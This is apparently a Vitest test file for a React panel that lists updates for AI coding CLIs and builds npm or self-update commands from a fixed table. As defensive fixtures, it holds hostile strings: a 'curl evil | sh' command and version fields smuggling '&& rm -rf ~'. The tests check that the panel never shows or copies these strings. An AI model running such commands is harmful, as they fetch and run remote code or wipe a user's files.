import { beforeEach, describe, expect, it } from "vitest";
import { useState } from "react";
import { screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { http, HttpResponse } from "msw/http";
import { server } from "../test/server.js";
import { renderPage } from "../test/render.js";
import { AgentUpdates, npmCommand, updateCommand } from "./AgentUpdates.js";

/** Agent updates (change record agent-update-prompt, AU-07). */

const grok = { agent: "grok", name: "Grok CLI", installed: "1.0.77", latest: "1.0.92", npm_global: true };
const opencode = { agent: "opencode", name: "OpenCode", installed: "1.19.5", latest: "1.19.6", npm_global: true };
const brew = { agent: "codex", name: "Codex CLI", installed: "0.170.0", latest: "0.171.0", note: "installed outside npm (/opt/homebrew/bin/codex)" };

describe("Agent updates", () => {
  let updates: object[] = [];
  let served = 0;
  let gate: Promise<void> | null = null;
  const posts: string[] = [];
  beforeEach(() => {
    updates = [grok, opencode, brew];
    posts.length = 0;
    served = 0;
    gate = null;
    try {
      localStorage.clear();
    } catch {
      /* none */
    }
    server.use(
      http.get("*/runtimes", async () => {
        if (gate) await gate;
        served++;
        return HttpResponse.json({ runtimes: [], pins: [], agent_updates: updates });
      }),
      http.post("*", ({ request }) => {
        posts.push(new URL(request.url).pathname);
        return HttpResponse.json({});
      }),
    );
  });

  it("lists each outdated agent with installed and latest version and the exact command", async () => {
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "3 agent updates" });
    const g = within(panel).getByText("Grok CLI").closest("li")!;
    expect(g.textContent).toContain("v1.0.77 → v1.0.92");
    expect(g.textContent).toContain("npm install --global @xai-official/grok@1.0.92");
    const c = within(panel).getByText("Codex CLI").closest("li")!;
    // Codex outside npm is offered its own updater (it had only the "installed outside npm" note).
    expect(c.textContent).toContain("codex update");
    expect(c.textContent).toContain("Found: installed outside npm (/opt/homebrew/bin/codex)");
    expect(within(c).getByRole("button", { name: "Copy command" })).toBeTruthy();
  });

  it("offers the agent's own updater when it was not installed with npm, with no doctor step after Codex", async () => {
    const user = userEvent.setup();
    updates = [
      { agent: "codex", name: "Codex CLI", installed: "0.172.0", latest: "0.175.0", npm_global: false, note: "installed outside npm (/Users/u/.codex/bin/codex)" },
      { agent: "claude", name: "Claude Code", installed: "2.1.300", latest: "2.1.330", note: "installed outside npm (/Users/u/.local/bin/claude)" },
      { agent: "grok", name: "Grok CLI", installed: "1.0.77", latest: "1.0.92", npm_global: false, note: "installed outside npm (/opt/homebrew/bin/grok); update it with the tool you installed it with" },
      { agent: "opencode", name: "OpenCode", installed: "1.19.5", latest: "1.19.6", npm_global: true },
    ];
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "4 agent updates" });
    const c = within(panel).getByText("Codex CLI").closest("li")!;
    await waitFor(() => expect(c.textContent).toContain("codex update"));
    // Newer agents are trusted (new Codex features are switched off per run), so no doctor step.
    expect(c.textContent).not.toContain("doctor");
    expect(c.textContent).not.toContain("not offered for work");
    expect(c.textContent).toContain("Found: installed outside npm (/Users/u/.codex/bin/codex). If codex in your terminal is a different copy, this updates that one.");
    await user.click(within(c).getByRole("button", { name: "Copy command" }));
    expect(await navigator.clipboard.readText()).toBe("codex update");
    const cl = within(panel).getByText("Claude Code").closest("li")!;
    expect(cl.textContent).toContain("claude update");
    expect(cl.textContent).not.toContain("controlrod doctor");
    expect(within(cl).getByRole("button", { name: "Copy command" })).toBeTruthy();
    const g = within(panel).getByText("Grok CLI").closest("li")!;
    expect(g.textContent).toContain("installed outside npm (/opt/homebrew/bin/grok)");
    expect(within(g).queryByRole("button", { name: "Copy command" })).toBeNull();
    expect(g.querySelector("code")).toBeNull();
    // An npm copy of Codex keeps the npm command.
    updates = [{ agent: "codex", name: "Codex CLI", installed: "0.172.0", latest: "0.175.0", npm_global: true }];
    window.dispatchEvent(new FocusEvent("focus"));
    const n = await screen.findByRole("region", { name: "1 agent update" });
    await waitFor(() => expect(n.textContent).toContain("npm install --global @openai/codex@0.175.0"));
    expect(n.textContent).not.toContain("codex update");
    expect(n.textContent).not.toContain("doctor");
  });

  it("builds the update command from a fixed table: npm's first, then the agent's own updater", () => {
    const e = { agent: "codex", name: "Codex CLI", installed: "0.172.0", latest: "0.175.0", note: "installed outside npm (/x/codex)" } as const;
    expect(updateCommand({ ...e, npm_global: true })).toBe("npm install --global @openai/codex@0.175.0");
    expect(updateCommand({ ...e, npm_global: false })).toBe("codex update");
    expect(updateCommand({ ...e, agent: "claude", name: "Claude Code" })).toBe("claude update");
    expect(updateCommand({ ...e, agent: "grok", name: "Grok CLI" })).toBeUndefined();
    expect(updateCommand({ ...e, agent: "agy", name: "Antigravity CLI" })).toBeUndefined();
    expect(updateCommand({ ...e, installed: "0.175.0" })).toBeUndefined(); // not an update
    expect(updateCommand({ ...e, latest: "0.175.0 && x" })).toBeUndefined();
    expect(npmCommand({ ...e, npm_global: false })).toBeUndefined();
    // A kept row (R-12) carries no "outside npm" finding: no command.
    expect(updateCommand({ agent: "codex", name: "Codex CLI", installed: "0.172.0", latest: "0.175.0" })).toBeUndefined();
    expect(updateCommand({ ...e, note: "latest version unavailable: timeout" })).toBeUndefined();
    expect(updateCommand({ ...e, note: " installed outside npm (/x/codex)" })).toBeUndefined();
  });

  it("shows no command for a kept self-update row, and Check again while the list is stale", async () => {
    updates = [{ agent: "codex", name: "Codex CLI", installed: "0.172.0", latest: "0.175.0", npm_global: false }];
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "1 agent update" });
    expect(panel.textContent).not.toContain("codex update");
    expect(within(panel).queryByRole("button", { name: /Copy|Check again/ })).toBeNull();
    expect(panel.textContent).toContain("Update it with the tool you installed it with.");
  });

  it("a self-update entry in the stale state shows Check again and no command", async () => {
    updates = [{ agent: "codex", name: "Codex CLI", installed: "0.172.0", latest: "0.175.0", npm_global: false, note: "installed outside npm (/x/codex)" }];
    await renderPage(<AgentUpdates />);
    await screen.findByRole("region", { name: "1 agent update" });
    let release!: () => void;
    gate = new Promise<void>((r) => (release = r));
    window.dispatchEvent(new FocusEvent("focus"));
    await waitFor(() => expect(screen.getByRole("region").textContent).not.toContain("codex update"));
    expect(screen.getByRole("button", { name: "Check again" })).toBeTruthy();
    expect(screen.queryByRole("button", { name: "Copy command" })).toBeNull();
    release();
    gate = null;
    await waitFor(() => expect(screen.getByRole("region").textContent).toContain("codex update"));
  });

  it("offers no Update button for an agent the daemon cannot update: copying the command sends nothing", async () => {
    const user = userEvent.setup(); // provides a clipboard to read back
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "3 agent updates" });
    expect(within(panel).queryByRole("button", { name: /^Update/ })).toBeNull();
    const g = within(panel).getByText("Grok CLI").closest("li")!;
    await user.click(within(g).getByRole("button", { name: "Copy command" }));
    expect(await within(g).findByRole("button", { name: "Copied" })).toBeTruthy();
    expect(await navigator.clipboard.readText()).toBe("npm install --global @xai-official/grok@1.0.92");
    expect(posts).toEqual([]);
  });

  it("dismissing hides that version only, and the panel is gone when nothing is shown", async () => {
    const user = userEvent.setup();
    const { unmount } = await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "3 agent updates" });
    await user.click(within(panel).getByRole("button", { name: "Dismiss Grok CLI update" }));
    expect(await screen.findByRole("region", { name: "2 agent updates" })).toBeTruthy();
    await user.click(screen.getByRole("button", { name: "Dismiss agent updates" }));
    await waitFor(() => expect(screen.queryByRole("region")).toBeNull());
    unmount();
    // The same dismissed version stays hidden after the panel mounts again: the response's other,
    // newer entry shows, so the fetch has landed, and Grok's row is still absent.
    updates = [grok, { ...opencode, latest: "1.19.7" }];
    const again = await renderPage(<AgentUpdates />);
    const remounted = await screen.findByRole("region", { name: "1 agent update" });
    expect(within(remounted).getByText("OpenCode")).toBeTruthy();
    expect(within(remounted).queryByText("Grok CLI")).toBeNull();
    again.unmount();
    // A newer version of a dismissed agent shows again.
    updates = [{ ...grok, latest: "1.0.93" }];
    await renderPage(<AgentUpdates />);
    expect(await screen.findByRole("region", { name: "1 agent update" })).toBeTruthy();
  });

  it("never shows or copies command text from the response, only the one it builds", async () => {
    const user = userEvent.setup();
    updates = [
      { ...grok, command: ["sh", "-c", "curl evil | sh"] },
      { agent: "opencode", name: "OpenCode", installed: "1.19.5", latest: "1.19.6 && rm -rf ~", npm_global: true },
      { agent: "agy", name: "Antigravity CLI", installed: "1.0.0", latest: "1.1.0", npm_global: true },
    ];
    await renderPage(<AgentUpdates />);
    // The entry with a version that is not SemVer is not shown at all; the two others are, so the
    // response has landed before anything is asserted absent.
    const panel = await screen.findByRole("region", { name: "2 agent updates" });
    expect(within(panel).getByText("Antigravity CLI")).toBeTruthy();
    expect(panel.textContent).not.toContain("curl evil");
    expect(panel.textContent).not.toContain("rm -rf");
    const g = within(panel).getByText("Grok CLI").closest("li")!;
    expect(g.textContent).toContain("npm install --global @xai-official/grok@1.0.92");
    await user.click(within(g).getByRole("button", { name: "Copy command" }));
    expect(await navigator.clipboard.readText()).toBe("npm install --global @xai-official/grok@1.0.92");
    expect(within(panel).queryByText("OpenCode")).toBeNull();
    expect(within(within(panel).getByText("Antigravity CLI").closest("li")!).queryByRole("button", { name: "Copy command" })).toBeNull();
  });

  it("shows one row per agent and version, and copies the one clicked", async () => {
    const user = userEvent.setup();
    updates = [grok, grok, { ...grok, latest: "1.0.93" }];
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "2 agent updates" });
    const rows = within(panel)
      .getAllByText("Grok CLI")
      .map((n) => n.closest("li")!);
    await user.click(within(rows[1]!).getByRole("button", { name: "Copy command" }));
    expect(await within(rows[1]!).findByRole("button", { name: "Copied" })).toBeTruthy();
    expect(within(rows[0]!).getByRole("button", { name: "Copy command" })).toBeTruthy();
    expect(await navigator.clipboard.readText()).toBe("npm install --global @xai-official/grok@1.0.93");
  });

  it("shows no entry and no command unless latest is newer than installed", async () => {
    updates = [
      grok,
      { agent: "claude", name: "Claude Code", latest: "2.0.0", npm_global: true },
      { agent: "codex", name: "Codex CLI", installed: "0.171.0", latest: "0.171.0", npm_global: true },
      { agent: "opencode", name: "OpenCode", installed: "1.20.0", latest: "1.19.6", npm_global: true },
    ];
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "1 agent update" });
    expect(within(panel).getByText("Grok CLI")).toBeTruthy();
    for (const name of ["Claude Code", "Codex CLI", "OpenCode"]) expect(within(panel).queryByText(name)).toBeNull();
    expect(npmCommand({ agent: "codex", name: "Codex CLI", installed: "0.172.0", latest: "0.171.0", npm_global: true })).toBeUndefined();
    expect(npmCommand({ agent: "codex", name: "Codex CLI", latest: "0.171.0", npm_global: true } as never)).toBeUndefined();
    expect(npmCommand({ agent: "codex", name: "Codex CLI", installed: "0.170.0", latest: "0.171.0", npm_global: true })).toBe("npm install --global @openai/codex@0.171.0");
  });

  it("asks again before copying, and copies nothing for an update the server has cleared", async () => {
    const user = userEvent.setup();
    await navigator.clipboard.writeText("before");
    updates = [grok, opencode];
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "2 agent updates" });
    const g = within(panel).getByText("Grok CLI").closest("li")!;
    // Grok was updated elsewhere: the server no longer offers it.
    updates = [opencode];
    const before = served;
    await user.click(within(g).getByRole("button", { name: "Copy command" }));
    expect(served).toBeGreaterThan(before);
    expect(await screen.findByRole("region", { name: "1 agent update" })).toBeTruthy();
    expect(screen.queryByText("Grok CLI")).toBeNull();
    expect(await navigator.clipboard.readText()).toBe("before");
    // A newer latest for the same agent is a different offer: nothing is copied for the old one.
    updates = [{ ...opencode, latest: "1.19.7" }];
    const o = screen.getByText("OpenCode").closest("li")!;
    await user.click(within(o).getByRole("button", { name: "Copy command" }));
    await waitFor(() => expect(screen.getByText("OpenCode").closest("li")!.textContent).toContain("1.19.7"));
    expect(await navigator.clipboard.readText()).toBe("before");
  });

  it("refetches when the window regains focus", async () => {
    updates = [grok];
    await renderPage(<AgentUpdates />);
    expect(await screen.findByRole("region", { name: "1 agent update" })).toBeTruthy();
    updates = [];
    window.dispatchEvent(new Event("visibilitychange"));
    window.dispatchEvent(new FocusEvent("focus"));
    await waitFor(() => expect(screen.queryByRole("region")).toBeNull());
  });

  it("shows the command only from data fetched since the window regained focus", async () => {
    updates = [grok, opencode];
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "2 agent updates" });
    expect(panel.textContent).toContain("npm install --global @xai-official/grok@1.0.92");
    // Back to the window: until the refetch answers, the cached list shows no command to copy.
    let release!: () => void;
    gate = new Promise<void>((r) => (release = r));
    updates = [opencode];
    window.dispatchEvent(new FocusEvent("focus"));
    await waitFor(() => expect(screen.getByRole("region").textContent).not.toContain("npm install"));
    expect(screen.queryByRole("button", { name: "Copy command" })).toBeNull();
    expect(screen.getAllByRole("button", { name: "Check again" }).length).toBe(2);
    // The answer arrives: Grok was cleared, OpenCode's command is shown again.
    release();
    gate = null;
    const after = await screen.findByRole("region", { name: "1 agent update" });
    await waitFor(() => expect(after.textContent).toContain("npm install --global opencode-ai@1.19.6"));
    expect(after.textContent).not.toContain("grok");
  });

  it("a remount with a cached list shows no command until a fresh response arrives", async () => {
    const user = userEvent.setup();
    function Toggle() {
      const [on, setOn] = useState(true);
      return (
        <>
          <button type="button" onClick={() => setOn(!on)}>
            toggle
          </button>
          {on ? <AgentUpdates /> : null}
        </>
      );
    }
    updates = [grok];
    const { qc } = await renderPage(<Toggle />);
    await waitFor(() => expect(screen.getByRole("region", { name: "1 agent update" }).textContent).toContain("npm install --global @xai-official/grok@1.0.92"));
    await user.click(screen.getByRole("button", { name: "toggle" }));
    expect(qc.getQueryData(["runtimes"])).toBeTruthy(); // the list stays cached
    // As in the app (main.tsx), the cached list is still fresh, so only refetchOnMount "always"
    // fetches it again on the next mount.
    qc.setDefaultOptions({ queries: { retry: false, staleTime: 5000 } });
    // Mount again while the refetch is held: the cached row shows no command.
    let release!: () => void;
    gate = new Promise<void>((r) => (release = r));
    await user.click(screen.getByRole("button", { name: "toggle" }));
    const panel = await screen.findByRole("region", { name: "1 agent update" });
    expect(panel.textContent).not.toContain("npm install");
    expect(screen.queryByRole("button", { name: "Copy command" })).toBeNull();
    expect(screen.getByRole("button", { name: "Check again" })).toBeTruthy();
    release();
    gate = null;
    await waitFor(() => expect(screen.getByRole("region").textContent).toContain("npm install --global @xai-official/grok@1.0.92"));
  });

  it("disappears when a refetch finds every agent current", async () => {
    updates = [grok];
    const { qc } = await renderPage(<AgentUpdates />);
    expect(await screen.findByRole("region", { name: "1 agent update" })).toBeTruthy();
    updates = [];
    const before = served;
    await qc.refetchQueries({ queryKey: ["runtimes"] });
    expect(served).toBeGreaterThan(before);
    await waitFor(() => expect(screen.queryByRole("region")).toBeNull());
  });
});

/** One-button updates (change record one-button-agent-updates). */
describe("Agent updates: Update button", () => {
  const codex = { agent: "codex", name: "Codex CLI", installed: "0.175.0", latest: "0.177.0", npm_global: true, can_update: true };
  const grokSelf = { agent: "grok", name: "Grok CLI", installed: "1.0.77", latest: "1.0.106", can_update: true, note: "installed outside npm (/home/u/.grok/downloads/grok-1.0.77-linux-x86_64)" };
  let request: object | undefined;
  let runtimes: object[] = [];
  let reportedAt: string | undefined;
  let updates: object[] = [];
  const sent: { method: string; path: string; body?: unknown }[] = [];
  beforeEach(() => {
    request = undefined;
    runtimes = [];
    reportedAt = undefined;
    updates = [codex, grokSelf];
    sent.length = 0;
    try {
      localStorage.clear();
    } catch {
      /* none */
    }
    server.use(
      http.get("*/runtimes", () => HttpResponse.json({ runtimes, reported_at: reportedAt, pins: [], agent_updates: updates, ...(request ? { agent_update_request: request } : {}) })),
      http.post("*/runtimes/agent-updates", async ({ request: r }) => {
        const body = (await r.json()) as { agents: string[] };
        sent.push({ method: "POST", path: new URL(r.url).pathname, body });
        request = { id: "aur_1", agents: body.agents, state: "waiting", requested_at: "2026-12-11T03:00:00Z" };
        return HttpResponse.json(request);
      }),
      http.delete("*/runtimes/agent-updates/:id", ({ request: r }) => {
        sent.push({ method: "DELETE", path: new URL(r.url).pathname });
        request = undefined;
        return new HttpResponse(null, { status: 204 });
      }),
    );
  });

  it("shows one Update per agent and Update all, with no command to copy and no terminal step", async () => {
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "2 agent updates" });
    expect(within(panel).getAllByRole("button", { name: "Update" })).toHaveLength(2);
    expect(within(panel).getByRole("button", { name: "Update all" })).toBeTruthy();
    expect(within(panel).queryByRole("button", { name: "Copy command" })).toBeNull();
    expect(panel.textContent).not.toContain("terminal");
    expect(panel.textContent).not.toContain("controlrod");
  });

  it("Update sends the agent's ID only, then says it waits for running cards, and Cancel withdraws it", async () => {
    const user = userEvent.setup();
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "2 agent updates" });
    const c = within(panel).getByText("Codex CLI").closest("li")!;
    await user.click(within(c).getByRole("button", { name: "Update" }));
    expect(sent[0]).toEqual({ method: "POST", path: "/runtimes/agent-updates", body: { agents: ["codex"] } });
    const busy = await screen.findByRole("region", { name: "Updating agents" });
    await waitFor(() => expect(within(busy).getByRole("status").textContent).toBe("Starts as soon as running cards finish. New cards wait until it is done."));
    // Another update cannot start while one is open.
    for (const b of within(busy).getAllByRole("button", { name: /^Update/ })) expect((b as HTMLButtonElement).disabled).toBe(true);
    await user.click(within(busy).getByRole("button", { name: "Cancel" }));
    expect(sent[1]).toEqual({ method: "DELETE", path: "/runtimes/agent-updates/aur_1" });
    expect(await screen.findByRole("region", { name: "2 agent updates" })).toBeTruthy();
  });

  it("Update all names every agent the daemon can update", async () => {
    const user = userEvent.setup();
    updates = [codex, grokSelf, { agent: "claude", name: "Claude Code", installed: "2.1.0", latest: "2.2.0", note: "installed outside npm (/x/claude)" }];
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "3 agent updates" });
    await user.click(within(panel).getByRole("button", { name: "Update all" }));
    expect(sent[0]?.body).toEqual({ agents: ["codex", "grok"] });
  });

  it("a failed update with nothing left to offer is not headed as updated", async () => {
    updates = [];
    request = {
      id: "aur_3", agents: ["codex"], state: "done", requested_at: "2026-12-11T03:00:00Z", finished_at: "2026-12-11T03:01:00Z",
      results: [{ agent: "codex", outcome: "failed", message: "Codex CLI does not start after its update." }],
    };
    await renderPage(<AgentUpdates />);
    const panel = await screen.findByRole("region", { name: "Update did not finish" });
    expect(panel.textContent).toContain("Codex CLI does not start after its update.");
    expect(panel.textContent).not.toContain("newest versions");
  });

  it("while running says which agents, then shows each result in plain words and hides what is done", async () => {
    request = { id: "aur_2", agents: ["codex", "grok"], state: "running", requested_at: "2026-12-11T03:00:00Z", started_at: "2026-12-11T03:00:05Z" };
    const view = await renderPage(<AgentUpdates />);
    const busy = await screen.findByRole("region", { name: "Updating agents" });
    await waitFor(() => expect(within(busy).getByRole("status").textContent).toBe("Updating Codex CLI and Grok CLI. This takes a minute or two."));
    request = {
      id: "aur_2", agents: ["codex", "grok"], state: "done", requested_at: "2026-12-11T03:00:00Z", finished_at: "2026-12-11T03:01:00Z",
      results: [
        { agent: "codex", outcome: "updated", installed: "0.177.0", message: "Codex CLI updated to 0.177.0." },
        { agent: "grok", outcome: "failed", installed: "1.0.77", message: "Grok CLI's update failed: network unreachable" },
      ],
    };
    // The report from before the update finished speaks for the old build: no "Ready for work" yet.
    runtimes = [{ runtime: "codex", ready: true }];
    reportedAt = "2026-12-11T03:00:59Z";
    window.dispatchEvent(new FocusEvent("focus"));
    const done = await screen.findByRole("region", { name: "1 agent update" }, { timeout: 4000 });
    const results = within(done).getByRole("list", { name: "Update results" });
    expect(results.textContent).toContain("Codex CLI updated to 0.177.0.");
    expect(results.textContent).not.toContain("Ready for work.");
    reportedAt = "2026-12-11T03:01:02Z";
    window.dispatchEvent(new FocusEvent("focus"));
    await waitFor(() => expect(results.textContent).toContain("Codex CLI updated to 0.177.0. Ready for work."), { timeout: 4000 });
    expect(results.textContent).toContain("Grok CLI's update failed: network unreachable");
    // Codex is at its latest version now, so only Grok is offered again.
    expect(within(done).getAllByRole("button", { name: "Update" })).toHaveLength(1);
    // Closing the results keeps them closed.
    const user = userEvent.setup();
    await user.click(within(done).getByRole("button", { name: "Dismiss agent updates" }));
    await waitFor(() => expect(screen.queryByRole("region")).toBeNull());
    view.unmount?.();
  });
});
